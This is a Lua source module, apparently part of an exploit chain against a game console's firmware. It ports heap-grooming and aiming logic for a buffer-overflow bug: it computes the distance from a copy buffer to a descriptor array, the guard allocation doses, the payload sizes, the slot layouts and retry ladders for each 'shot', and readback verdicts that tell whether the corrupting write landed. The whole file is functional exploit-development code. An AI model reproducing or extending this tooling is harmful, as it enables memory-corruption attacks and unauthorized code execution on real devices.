-- s2_aim.lua — Deterministic wave geometry (port of CivSwitchFS 1.7.0 config.mjs)
-- Target: Switch 2 (Ounce) — Nora 2 Demo (Artemis Lua 5.1 VM)
-- Phase 2.2/2.3 (2026-12-20): pure arithmetic only.  Wired into Stage B behind
-- _G.S2_DET_WAVE == true (s2_race create_config builds the DET_SHOT config via
-- plan_aim_ladder / plan_shot_composition / validate_guard_plan; s2_wave uses
-- classify_shot_verdict and describe_dose).  Mirrors the reference functions so
-- the port can be unit-tested offline before any on-device change.
--
-- Reference: CivSwitchFS 1.7.0 src/core/config.mjs (commit b14513e)
--   predictMarkerOffset / isSafeDose / planAimLadder / payloadBytesForAim /
--   resolveBurstPages / nextShotStreak / isShotSafeAcrossRuns / planSafeShots /
--   planShotComposition / classifyShotVerdict / advanceShotPlan /
--   planNextAttemptConfig / describeDose / validateGuardPlan
--
-- Lua 5.1 notes: no bit ops needed; integers are doubles (all values < 2^53).

local M = {}

local str_format = string.format
local tbl_concat = table.concat

M.PAGE_BYTES           = 0x1000
M.COPY_CHUNK_BYTES     = 0x330
M.COPY_CHUNKS_PER_SLAB = 5
M.ARRAY_CHUNK_BYTES    = 0x600
M.HEADER_BYTES         = 0x12

-- Aim ladder (firmware 23.0.1 / production shot calibration)
M.LADDER_GUARD_COUNT    = 4
M.LADDER_MAX_RUN_PAGES  = 3
M.LADDER_START_RUNG     = 0
M.LADDER_CONFIRM_SHORTS = 6
M.LADDER_HOLD_AFTER_HIT = true
M.LADDER_STOP_AFTER_HIT = true

-- Burst sweep: one attempt per held class-2 page count
M.BURST_PAGE_SCHEDULE = {0, 1, 2, 3, 4, 5}
M.OBSERVED_RUN_PAGES  = {2, 3, 4}

local function is_int(v)
    return type(v) == "number" and v == math.floor(v) and v > -9007199254740992 and v < 9007199254740992
end

-- Distance from the trigger's copy buffer to the start of the descriptor array
-- (0 when the dose cannot leave the buffer below the array).
function M.predict_marker_offset(opts)
    local runPages    = opts.runPages
    local guardChunks = opts.guardChunks
    if not is_int(runPages) or runPages <= 0 then return 0 end
    if not is_int(guardChunks) or guardChunks < 0 then return 0 end
    local arrayChunk = opts.arrayChunk or 0
    if not is_int(arrayChunk) or arrayChunk < 0 then return 0 end
    local pageBytes       = opts.pageBytes or M.PAGE_BYTES
    local chunkBytes      = opts.chunkBytes or M.COPY_CHUNK_BYTES
    local arrayChunkBytes = opts.arrayChunkBytes or M.ARRAY_CHUNK_BYTES
    local perSlab     = math.floor(pageBytes / chunkBytes)
    local carvedPages = math.floor(guardChunks / perSlab)
    local chunkIndex  = guardChunks % perSlab
    local distance = (runPages - carvedPages) * pageBytes + arrayChunk * arrayChunkBytes
        - chunkIndex * chunkBytes
    if distance > 0 then return distance end
    return 0
end

-- A dose is safe when it carves one page fewer than the run it lands in.
function M.is_safe_dose(opts)
    local runPages    = opts.runPages
    local guardChunks = opts.guardChunks
    if not is_int(runPages) or runPages <= 0 then return false end
    if not is_int(guardChunks) or guardChunks < 0 then return false end
    return math.floor(guardChunks / M.COPY_CHUNKS_PER_SLAB) == (runPages - 1)
end

-- One rung per run size, ascending; rungs whose aim is not positive are skipped.
function M.plan_aim_ladder(opts)
    opts = opts or {}
    local guards      = opts.guardCount or M.LADDER_GUARD_COUNT
    local maxRunPages = opts.maxRunPages or M.LADDER_MAX_RUN_PAGES
    if guards < 0 then guards = 0 end
    local guardChunks = guards * 2
    local shots = {}
    for runPages = 1, maxRunPages do
        local aim = M.predict_marker_offset({runPages = runPages, guardChunks = guardChunks})
        if aim > 0 then
            shots[#shots + 1] = {
                runPages    = runPages,
                guardCount  = guards,
                guardChunks = guardChunks,
                carvedPages = math.floor(guardChunks / M.COPY_CHUNKS_PER_SLAB),
                chunkIndex  = guardChunks % M.COPY_CHUNKS_PER_SLAB,
                aim         = aim,
            }
        end
    end
    return shots
end

-- Path bytes needed so the marker + header fit in the last piece and the path
-- spans at least `minimumPieces` messages (the normalizer bug needs >1 piece).
function M.payload_bytes_for_aim(aim, slotSize, minimumPieces)
    if not is_int(aim) or aim <= 0 then return 0 end
    slotSize = slotSize or 0x800
    minimumPieces = minimumPieces or 2
    local required = aim + M.HEADER_BYTES + 1
    local pieces = math.max(minimumPieces, math.ceil(required / slotSize))
    return pieces * slotSize
end

-- Burst page count for a 1-based attempt number (schedule repeats).
function M.resolve_burst_pages(schedule, attemptNumber)
    schedule = schedule or M.BURST_PAGE_SCHEDULE
    if #schedule == 0 then return 0 end
    local attempt = math.max(1, attemptNumber or 1)
    local candidate = schedule[((attempt - 1) % #schedule) + 1]
    if is_int(candidate) and candidate > 0 then return candidate end
    return 0
end

-- Consecutive full shorts needed before the ladder may climb.
function M.next_shot_streak(opts)
    local verdict = opts.verdict
    if verdict ~= "short" then
        return {shorts = 0, confirmed = false}
    end
    local shorts = opts.shorts or 0
    if shorts < 0 then shorts = 0 end
    local nextShorts = shorts + 1
    local target = math.max(1, opts.needed or 1)
    return {shorts = nextShorts, confirmed = nextShorts >= target}
end

-- Whether a dose aimed at one run stays a harmless miss on every other run in
-- the list (over-carve, distance <= 0, or aim reaching the array = crossed).
function M.is_shot_safe_across_runs(opts)
    local aim = opts.aim
    if not is_int(aim) or aim <= 0 then
        return {ok = false, reason = "no-aim", crossed = {}}
    end
    local guardChunks     = opts.guardChunks
    local targetRunPages  = opts.targetRunPages
    local runPageList     = opts.runPageList or M.OBSERVED_RUN_PAGES
    local headerBytes     = opts.headerBytes or M.HEADER_BYTES
    local perSlab = math.floor(M.PAGE_BYTES / M.COPY_CHUNK_BYTES)
    local carvedPages = math.floor(guardChunks / perSlab)
    local crossed = {}
    for _, runPages in ipairs(runPageList) do
        if runPages ~= targetRunPages then
            if carvedPages >= runPages then
                crossed[#crossed + 1] = runPages
            else
                local distance = M.predict_marker_offset({runPages = runPages, guardChunks = guardChunks})
                if distance <= 0 or (aim + headerBytes) > distance then
                    crossed[#crossed + 1] = runPages
                end
            end
        end
    end
    if #crossed > 0 then
        return {ok = false, reason = "crosses-run", crossed = crossed}
    end
    return {ok = true, reason = nil, crossed = {}}
end

-- The safe shot for every run size the wave can reach (reference default
-- preference [3, 2, 4, 1] filtered by maxRunPages).
function M.plan_safe_shots(opts)
    opts = opts or {}
    local maxRunPages = opts.maxRunPages or 4
    local maxGuards   = opts.maxGuards or 4
    local preference  = opts.preference
    local order = {}
    if preference and #preference > 0 then
        for _, run in ipairs(preference) do order[#order + 1] = run end
    else
        for _, run in ipairs({3, 2, 4, 1}) do
            if run <= maxRunPages then order[#order + 1] = run end
        end
    end
    local crossRunList = {}
    for _, run in ipairs(M.OBSERVED_RUN_PAGES) do
        if run <= maxRunPages then crossRunList[#crossRunList + 1] = run end
    end
    local best = {}
    for guardCount = 1, maxGuards do
        local guardChunks = guardCount * 2
        local runPages = math.floor(guardChunks / M.COPY_CHUNKS_PER_SLAB) + 1
        if runPages <= maxRunPages and M.is_safe_dose({runPages = runPages, guardChunks = guardChunks}) then
            local aim = M.predict_marker_offset({runPages = runPages, guardChunks = guardChunks})
            if aim ~= 0 then
                local safe = M.is_shot_safe_across_runs({aim = aim, guardChunks = guardChunks,
                    targetRunPages = runPages, runPageList = crossRunList})
                if safe.ok then
                    local previous = best[runPages]
                    if not (previous and previous.aim <= aim) then
                        best[runPages] = {
                            runPages    = runPages,
                            guardCount  = guardCount,
                            guardChunks = guardChunks,
                            carvedPages = math.floor(guardChunks / M.COPY_CHUNKS_PER_SLAB),
                            chunkIndex  = guardChunks % M.COPY_CHUNKS_PER_SLAB,
                            aim         = aim,
                        }
                    end
                end
            end
        end
    end
    local shots, unreachable = {}, {}
    for _, runPages in ipairs(order) do
        local shot = best[runPages]
        if shot then shots[#shots + 1] = shot else unreachable[#unreachable + 1] = runPages end
    end
    return {shots = shots, unreachable = unreachable}
end

-- Shot composition and readback verdict helpers (Phase 2.3; reference config.mjs)
M.SHOT_PLAN_GUARD_DELAYS = {100000, 150000, 200000, 250000, 300000, 350000, 400000}

-- Slot plan for one safe shot: path pieces, spare path slots and rename guards.
-- Returns nil when the aim needs more path slots than exist or the dose needs more
-- rename slots than the composition can free.
function M.plan_shot_composition(opts)
    opts = opts or {}
    local guardCount  = opts.guardCount
    local aim         = opts.aim
    local pathSlots   = opts.pathSlots or {2, 3, 4, 5}
    local renameSlots = opts.renameSlots or {7, 8, 10, 11}
    local slotSize    = opts.slotSize or 0x800
    local payloadBytes = M.payload_bytes_for_aim(aim, slotSize)
    if not is_int(guardCount) or guardCount <= 0 or payloadBytes == 0 then return nil end
    if guardCount < #renameSlots then return nil end
    local pieces = payloadBytes / slotSize
    local fragmentCount = pieces - 1
    if fragmentCount > #pathSlots then return nil end
    local free = {}
    for i = fragmentCount + 1, #pathSlots do free[#free + 1] = pathSlots[i] end
    local borrowed = math.max(0, guardCount - #renameSlots)
    if borrowed > #free then return nil end
    local fragmentRoles, spareRoles, guardRoles = {}, {}, {}
    for i = 1, fragmentCount do fragmentRoles[i] = pathSlots[i] end
    for i = 1, borrowed do guardRoles[#guardRoles + 1] = free[i] end
    for i = 1, #renameSlots do guardRoles[#guardRoles + 1] = renameSlots[i] end
    for i = borrowed + 1, #free do spareRoles[#spareRoles + 1] = free[i] end
    return {payloadBytes = payloadBytes, pieces = pieces, fragmentRoles = fragmentRoles,
        spareRoles = spareRoles, guardRoles = guardRoles}
end

-- What one readback proves about the shot that just ran (reference classifyShotVerdict).
function M.classify_shot_verdict(readback)
    if type(readback) ~= "table" then return "unreadable" end
    local state, miss = readback.state, readback.miss
    if state == "aliased" then return "hit" end
    if state == "original" and miss == "total" then return "short" end
    if state == "original" or state == "displaced" then return "cross" end
    return "unreadable"
end

-- Next action for a shot plan after one readback (reference advanceShotPlan).
-- Lua index is 1-based.
function M.advance_shot_plan(opts)
    opts = opts or {}
    local shots = opts.shots
    local index = opts.index
    local current = (type(shots) == "table" and is_int(index)) and shots[index] or nil
    if not current then
        return {action = "stop", index = index, reason = "shot-plan-exhausted"}
    end
    local verdict = opts.verdict
    if verdict == "hit" then
        return {action = "done", index = index, shot = current}
    end
    if verdict ~= "short" then
        return {action = "abort", index = index, shot = current, reason = verdict}
    end
    if index + 1 > #shots then
        return {action = "stop", index = index, shot = current, reason = "no-safe-rung-left"}
    end
    return {action = "advance", index = index + 1, shot = shots[index + 1]}
end

-- Per-attempt configuration index after one attempt (reference planNextAttemptConfig).
function M.plan_next_attempt_config(opts)
    opts = opts or {}
    local current = math.max(1, math.floor(tonumber(opts.configAttempt) or 1))
    local verdict = opts.verdict
    local replaysLeft = math.max(0, math.floor(tonumber(opts.replaysLeft) or 0))
    local copyComplete = opts.copyComplete ~= false
    local doseProof = opts.doseProof ~= false
    if verdict == "hit" then
        if replaysLeft > 0 then
            return {configAttempt = current, replaysLeft = replaysLeft - 1, armed = false}
        end
        local limit = math.floor(tonumber(opts.replayLimit) or 0)
        if opts.hitNeedsReplay == true and limit > 0 then
            return {configAttempt = current, replaysLeft = limit, armed = true}
        end
        return {configAttempt = current, replaysLeft = 0, armed = false}
    end
    if verdict == "short" and copyComplete and doseProof then
        return {configAttempt = current + 1, replaysLeft = 0, armed = false}
    end
    return {configAttempt = current, replaysLeft = 0, armed = false}
end

-- What the guard dose actually held at the copy (reference describeDose): a guard
-- is live when its send started strictly before the trigger and had not returned.
function M.describe_dose(opts)
    opts = opts or {}
    local timings = opts.roleTimings
    local labels = opts.guardLabels or {}
    local chunksPerGuard = opts.chunksPerGuard or 2
    local live, late, gone, unknown = {}, {}, {}, {}
    for _, label in ipairs(labels) do
        local t = (type(timings) == "table") and timings[label] or nil
        local rs = t and t.relStartUs
        local re = t and t.relEndUs
        local rs_ok = type(rs) == "number" and rs == rs and rs ~= math.huge and rs ~= -math.huge
        local re_ok = type(re) == "number" and re == re and re ~= math.huge and re ~= -math.huge
        if not rs_ok or not re_ok then
            unknown[#unknown + 1] = {label = label, atUs = nil}
        elseif rs >= 0 then
            late[#late + 1] = {label = label, atUs = rs}
        elseif re <= 0 then
            gone[#gone + 1] = {label = label, atUs = re}
        else
            live[#live + 1] = label
        end
    end
    return {guardCount = #labels, liveCount = #live, chunks = #live * chunksPerGuard,
        expectedChunks = #labels * chunksPerGuard, live = live, late = late, gone = gone,
        unknown = unknown}
end

-- Check that the guard list is one the wave can launch (reference validateGuardPlan).
function M.validate_guard_plan(opts)
    opts = opts or {}
    local guardRoles = opts.guardRoles
    local guardDelays = opts.guardDelays
    local workerRoles = opts.workerRoles
    local fragmentRoles = opts.fragmentRoles or {2, 3, 4, 5}
    local renameSlots = {2, 3, 4, 5, 7, 8, 10, 11}
    if type(guardRoles) ~= "table" or #guardRoles == 0 then
        return {ok = false, error = "guard-roles-empty"}
    end
    local fragSet = {}
    for _, r in ipairs(fragmentRoles) do fragSet[r] = true end
    for _, role in ipairs(guardRoles) do
        if fragSet[role] then
            return {ok = false, error = "guard-role-owns-path-piece:" .. tostring(role)}
        end
    end
    if type(guardDelays) ~= "table" or #guardDelays ~= #guardRoles then
        return {ok = false, error = "guard-delays-length"}
    end
    local seen = {}
    for _, role in ipairs(guardRoles) do
        if seen[role] then return {ok = false, error = "guard-role-duplicate"} end
        seen[role] = true
    end
    local renameSet = {}
    for _, r in ipairs(renameSlots) do renameSet[r] = true end
    local workerSet = {}
    if type(workerRoles) == "table" then
        for _, r in ipairs(workerRoles) do workerSet[r] = true end
    end
    for k, role in ipairs(guardRoles) do
        if not is_int(role) or not renameSet[role] then
            return {ok = false, error = "guard-role-not-a-rename-slot:" .. tostring(role)}
        end
        if not workerSet[role] then
            return {ok = false, error = "guard-role-not-launched:" .. tostring(role)}
        end
        if k > 1 and not (guardDelays[k] > guardDelays[k - 1]) then
            return {ok = false, error = "guard-delays-not-ascending"}
        end
    end
    if opts.candidateReadInWave == true and seen[opts.candidateReadRole] then
        return {ok = false, error = "guard-role-owns-candidate-read:" .. tostring(opts.candidateReadRole)}
    end
    return {ok = true}
end

-- ---------------------------------------------------------------------------
-- Phase 2.4: readback-driven shot loop (reference core.js resolveShotPlan /
-- decideNextShot / formatShotRung / runAttemptLoop hold messages)
-- ---------------------------------------------------------------------------
M.HIT_REPLAY_ATTEMPTS        = 2
M.STOP_ON_DISPLACED_READBACK = true

-- Resolve the safe shot plan once: one rung per run size (planAimLadder), each
-- composed with planShotComposition; rungs over the slot budget are listed as
-- unreachable. Lua index is 1-based (startRung is the 0-based rung override).
function M.build_shot_plan(opts)
    opts = opts or {}
    local guardCount  = opts.guardCount or M.LADDER_GUARD_COUNT
    local maxRunPages = opts.maxRunPages or M.LADDER_MAX_RUN_PAGES
    local ladder = M.plan_aim_ladder({guardCount = guardCount, maxRunPages = maxRunPages})
    local shots, unreachable = {}, {}
    for _, runPages in ipairs(opts.unreachable or {}) do
        unreachable[#unreachable + 1] = runPages
    end
    for _, rung in ipairs(ladder) do
        local comp = M.plan_shot_composition({guardCount = rung.guardCount, aim = rung.aim})
        if comp then
            local shot = {}
            for k, v in pairs(rung) do shot[k] = v end
            for k, v in pairs(comp) do shot[k] = v end
            shots[#shots + 1] = shot
        else
            unreachable[#unreachable + 1] = rung.runPages
        end
    end
    local startRung = math.floor(tonumber(opts.startRung) or M.LADDER_START_RUNG)
    if startRung < 0 then startRung = 0 end
    local index = startRung + 1
    if #shots > 0 and index > #shots then index = #shots end
    local confirmations = math.floor(tonumber(opts.confirmations) or M.LADDER_CONFIRM_SHORTS)
    if confirmations < 1 then confirmations = 1 end
    local holdAfterHit = opts.holdAfterHit
    if holdAfterHit == nil then holdAfterHit = (M.LADDER_HOLD_AFTER_HIT == true) end
    local stopAfterHit = opts.stopAfterHit
    if stopAfterHit == nil then stopAfterHit = (M.LADDER_STOP_AFTER_HIT == true) end
    return {
        shots               = shots,
        unreachable         = unreachable,
        index               = index,
        holdAfterHit        = holdAfterHit,
        stopAfterHit        = stopAfterHit,
        hit                 = false,
        confirmations       = confirmations,
        shorts              = 0,
        lastRungRetries     = nil,
        lastRungRetriesMax  = math.floor(tonumber(opts.lastRungRetries) or 2),
    }
end

-- One line naming the rung this attempt fires and the runs the plan cannot reach
-- (reference formatShotRung).
function M.format_shot_rung(shot, plan)
    if type(shot) ~= "table" then return "Safe shot: none" end
    local index = (type(plan) == "table" and tonumber(plan.index)) or 1
    local total = (type(plan) == "table" and type(plan.shots) == "table") and #plan.shots or 1
    local slots = {}
    for i, r in ipairs(shot.guardRoles or {}) do slots[i] = tostring(r) end
    local text = str_format("Safe shot %d/%d: run %d · %d guards (slots %s) · aim 0x%x · payload 0x%x · %d path pieces",
        index, total, shot.runPages or 0, shot.guardCount or 0, tbl_concat(slots, ","),
        shot.aim or 0, shot.payloadBytes or 0, #(shot.fragmentRoles or {}))
    local unreachable = (type(plan) == "table" and plan.unreachable) or {}
    if #unreachable > 0 then
        local parts = {}
        for i, r in ipairs(unreachable) do parts[i] = tostring(r) end
        text = text .. " · no safe rung for run " .. tbl_concat(parts, ",") .. " at this guard budget"
    end
    return text
end

-- What the readback allows next (reference decideNextShot). Mutates plan;
-- returns nil when no decision applies (no plan, empty plan, or no readback).
-- opts = {plan, verdict, canaryDamage, addressAttempted, searchBlind}
function M.decide_next_shot(opts)
    opts = opts or {}
    local plan = opts.plan
    if type(plan) ~= "table" or type(plan.shots) ~= "table" or #plan.shots == 0 then
        return nil
    end
    if opts.verdict == nil then
        return nil
    end
    local shot = plan.shots[plan.index]
    if type(shot) ~= "table" then return nil end
    local shotLabel = str_format("run %d · %d guards · aim 0x%x",
        shot.runPages or 0, shot.guardCount or 0, shot.aim or 0)
    local verdict = opts.verdict
    if verdict == "short" and opts.canaryDamage == true then
        return {action = "abort", message = "Safe shot read back short on run " ..
            tostring(shot.runPages) .. ", but the canary moved: the write may have landed past the " ..
            "primed slots. Stopping instead of climbing to a longer aim. Reboot the console hard before the next run."}
    end
    local needed = plan.confirmations
    if needed == nil then needed = 1 end
    local streak = M.next_shot_streak({shorts = plan.shorts, verdict = verdict, needed = needed})
    plan.shorts = streak.shorts
    if verdict == "hit" then
        plan.shorts = 0
        plan.hit = true
        if plan.stopAfterHit == true and opts.addressAttempted ~= true and opts.searchBlind ~= true then
            return {action = "stop", message = "Safe shot hit on " .. shotLabel ..
                ": the rung is proven, so the run stops here instead of firing the remaining attempts at the same aim."}
        end
    end
    if verdict == "short" and plan.holdAfterHit == true and plan.hit == true then
        return {action = "hold", message = "Safe shot read back short on " .. shotLabel ..
            ": the rung already hit, so it is held instead of climbing to a longer aim."}
    end
    local decision = M.advance_shot_plan({shots = plan.shots, index = plan.index, verdict = verdict})
    if decision.action == "advance" then
        if not streak.confirmed and plan.shorts > 0 then
            return {action = "hold", message = "Safe shot read back short on " .. shotLabel ..
                " (" .. tostring(plan.shorts) .. "/" .. tostring(plan.confirmations or 1) ..
                " confirmations): the rung stays until the short repeats, because one attempt is one measurement and the layout can move between them."}
        end
        plan.index = decision.index
        plan.shorts = 0
        local nextShot = decision.shot
        return {action = "advance", message = "Safe shot read back short on " .. shotLabel ..
            ": the array is intact, so the next attempt targets run " .. tostring(nextShot.runPages) ..
            " with " .. tostring(nextShot.guardCount) .. " guards at aim 0x" ..
            str_format("%x", nextShot.aim or 0) .. "."}
    end
    if decision.action == "stop" then
        if plan.lastRungRetries == nil then
            plan.lastRungRetries = plan.lastRungRetriesMax or 2
        end
        if plan.lastRungRetries > 0 then
            plan.lastRungRetries = plan.lastRungRetries - 1
            return {action = "hold", message = "Safe shot read back short on " .. shotLabel ..
                ": the last rung is retried instead of aiming longer (" ..
                tostring(plan.lastRungRetries) .. " retries left)."}
        end
        return {action = "stop", message = "Safe shot read back short on " .. shotLabel ..
            " and no rung is left: every planned shape missed, so the wave stopped instead of " ..
            "aiming longer. State is safe to restart."}
    end
    if decision.action == "abort" then
        return {action = "abort", message = "Safe shot readback is " .. tostring(verdict) .. " on " ..
            shotLabel .. ": the copy may have entered the descriptor array, so the run stops here " ..
            "instead of firing a longer aim. Reboot the console hard (hold power 15 seconds) before the next run."}
    end
    return nil
end

-- Why the sweep holds configuration N after a safe attempt that did not advance
-- (reference runAttemptLoop hold messages). Returns nil when the config advanced.
-- opts = {configAttempt, verdict, copyStepsCompleted, copyStepsExpected, doseProof, doseWaves}
function M.explain_config_hold(opts)
    opts = opts or {}
    local configAttempt = math.max(1, math.floor(tonumber(opts.configAttempt) or 1))
    local verdict = opts.verdict
    local stepsCompleted = tonumber(opts.copyStepsCompleted) or 0
    local stepsExpected = tonumber(opts.copyStepsExpected) or 0
    local doseProof = opts.doseProof == true
    if verdict == "hit" then
        return "Safe shot hit: the sweep holds configuration " .. configAttempt ..
            " because the hit landed when the run was exactly the dose, and one more held page would be the over-carve."
    elseif verdict ~= "short" then
        return "Attempt read no usable verdict (" .. tostring(verdict) .. " · copy-steps=" ..
            tostring(stepsCompleted) .. "/" .. tostring(stepsExpected) ..
            "), so the sweep holds configuration " .. configAttempt ..
            " instead of charging another page on it."
    elseif not doseProof then
        return "Safe shot read short, but no copy wave carried the full dose (0 of " ..
            tostring(tonumber(opts.doseWaves) or 0) ..
            " waves), so the sweep holds configuration " .. configAttempt ..
            " instead of charging a page on a short that only proves the dose was small."
    else
        return "Safe shot read short, but the copy stopped at " .. tostring(stepsCompleted) .. "/" ..
            tostring(stepsExpected) .. " steps, so the sweep holds configuration " .. configAttempt ..
            " instead of charging another page on an incomplete proof."
    end
end

-- ---------------------------------------------------------------------------
-- Phase 2.5: regime gate (reference steps/regime.mjs + log-format.mjs)
-- The buffer-manager level is 0-based counter[3] (cmd 1009). Winning production
-- starts span 0x4000..0x4c000; the canonical fresh boot reads 0x40000 and the
-- gate is an exact no-op there (level <= target). Log-only in this build: the
-- drain phases (read-fill / write-park battery / teardown) are not implemented.
-- ---------------------------------------------------------------------------
M.REGIME_TARGET_C3             = 0x40000   -- reference REGIME_TARGET_C3
M.REGIME_DRAIN_MAX_CYCLES      = 8         -- reference REGIME_DRAIN_MAX_CYCLES
M.REGIME_DRAIN_FILE_BYTES      = 0x700000  -- reference REGIME_DRAIN_FILE_BYTES
M.REGIME_DRAIN_SAVE_GUARD_BYTES = 0x1000000 -- reference REGIME_DRAIN_SAVE_GUARD_BYTES
M.REGIME_READFILL_BLOCK_BYTES  = 0x28000   -- reference REGIME_READFILL_BLOCK_BYTES
M.REGIME_READFILL_POLL_BYTES   = 0x400000  -- reference REGIME_READFILL_POLL_BYTES
M.REGIME_READFILL_MAX_BYTES    = 0x6000000 -- reference REGIME_READFILL_MAX_BYTES
M.REGIME_BAND_LOW_C3           = 0x4000    -- corpus: winning production starts 0x4000..0x4c000
M.REGIME_BAND_HIGH_C3          = 0x4c000

-- 0-based counter access, nil-safe (reference heapCounterAt / formatHeapCounter)
function M.heap_counter_at(counters, index)
    if type(counters) ~= "table" then return nil end
    local value = counters[index]
    if type(value) ~= "number" then return nil end
    return value
end

function M.format_heap_counter(counter)
    if type(counter) ~= "number" then return "unavailable" end
    return str_format("0x%x", counter)
end

-- read_allocation_counters is 1-based (counters[4] = 0-based counter[3]);
-- reference vectors are 0-based (fields[3] = counter[3]).
function M.regime_vector_from_1based(counters)
    if type(counters) ~= "table" then return nil end
    local v = {}
    for i = 0, 15 do
        v[i] = counters[i + 1]
    end
    return v
end

function M.format_heap_baseline_line(vector)
    return "Heap baseline: counter5=" .. M.format_heap_counter(M.heap_counter_at(vector, 5)) ..
        " · state=" .. M.format_heap_counter(M.heap_counter_at(vector, 3)) ..
        " · c4=" .. M.format_heap_counter(M.heap_counter_at(vector, 4)) ..
        " · c9=" .. M.format_heap_counter(M.heap_counter_at(vector, 9))
end

local function regime_counter_delta(before, after, index)
    local first = M.heap_counter_at(before, index)
    local second = M.heap_counter_at(after, index)
    if first == nil or second == nil then return nil end
    return second - first
end

local function regime_slab_step(before, after)
    local pages = regime_counter_delta(before, after, 3)
    if pages == nil or pages == 0 or (pages % 0x1000) ~= 0 then return "none" end
    if pages > 0 then return str_format("+%dp", pages / 0x1000) end
    return str_format("-%dp", -pages / 0x1000)
end

local function regime_page_step(before, after)
    local step = regime_slab_step(before, after)
    if step ~= "none" then return step end
    local delta = regime_counter_delta(before, after, 3)
    if delta == 0 then return "0p" end
    return "?"
end

local function regime_carve_shape(candidate_pages, slots_pages)
    local carved = {}
    local tokens = {candidate_pages, slots_pages}
    for i = 1, 2 do
        if tokens[i] == "?" then return "?" end
        carved[i] = (tokens[i] ~= "0p")
    end
    local count = 0
    if carved[1] then count = count + 1 end
    if carved[2] then count = count + 1 end
    if count == 2 then return "both" end
    if count == 1 then return "one" end
    return "none"
end

-- Reference formatRegimeLine: vectors are 0-based (fields[3] = counter[3]).
function M.format_regime_line(attempt_state)
    local state = attempt_state or {}
    local candidate = state.candidateOpenCounters
    local slots = state.baselinesOpenCounters
    local candidate_pages = (type(candidate) == "table")
        and regime_page_step(candidate.before, candidate.after) or "?"
    local slots_pages = (type(slots) == "table")
        and regime_page_step(slots.before, slots.after) or "?"
    return "REGIME: start=" .. M.format_heap_counter(M.heap_counter_at(state.baselineVector, 3)) ..
        " before=" .. M.format_heap_counter(M.heap_counter_at(state.aliasEntryState, 3)) ..
        " end=" .. M.format_heap_counter(M.heap_counter_at(state.copyEndState, 3)) ..
        " pin=" .. M.format_heap_counter(M.heap_counter_at(state.pinStateAfter, 3)) ..
        " · pages: candidate=" .. candidate_pages .. " slots=" .. slots_pages ..
        " · carve=" .. regime_carve_shape(candidate_pages, slots_pages) ..
        " · alias=" .. tostring(state.aliasReadbackState or "none") ..
        " miss=" .. tostring(state.aliasReadbackMiss or "-")
end

-- Gate decision on the buffer-manager level (reference runRegimeGate: level <=
-- target is the in-band no-op; above the band the drain would run).
function M.regime_gate_eval(level, target)
    target = tonumber(target) or M.REGIME_TARGET_C3
    if type(level) ~= "number" then
        return {ok = false, error = "counters-unavailable", level = nil, target = target,
            inBand = false, pagesAbove = nil}
    end
    local in_band = level <= target
    local pages_above = 0
    if not in_band then pages_above = (level - target) / 0x1000 end
    return {ok = true, level = level, target = target, inBand = in_band, pagesAbove = pages_above}
end

-- Gate log lines. In-band strings are the reference text verbatim; the
-- above-band log-only text names the mode because this build never drains.
function M.format_regime_gate_lines(level, target, opts)
    opts = opts or {}
    local eval = M.regime_gate_eval(level, target)
    local target_text = M.format_heap_counter(eval.target)
    if eval.ok ~= true then
        local name = opts.error or eval.error
        return {"REGIME GATE: setup failure (" .. tostring(name) .. "); log-only, continuing."}
    end
    if eval.inBand then
        return {
            "The heap window already sits in the shot band; the attempts run unaided.",
            "REGIME GATE: level=" .. M.format_heap_counter(level) .. " target=" .. target_text ..
                ", no phase to run.",
        }
    end
    local pages = tostring(eval.pagesAbove)
    if opts.logOnly ~= false then
        return {
            "The heap window sits " .. pages .. " pages above the shot band; this gate is log-only, " ..
                "so the attempts run without a drain.",
            "REGIME GATE: level=" .. M.format_heap_counter(level) .. " target=" .. target_text ..
                " · log-only (above band by " .. pages .. " pages; drain not run).",
        }
    end
    return {
        "The heap window sits " .. pages .. " pages above the shot band; closing it before the attempts.",
        "REGIME GATE: level=" .. M.format_heap_counter(level) .. " target=" .. target_text .. ".",
    }
end

return M
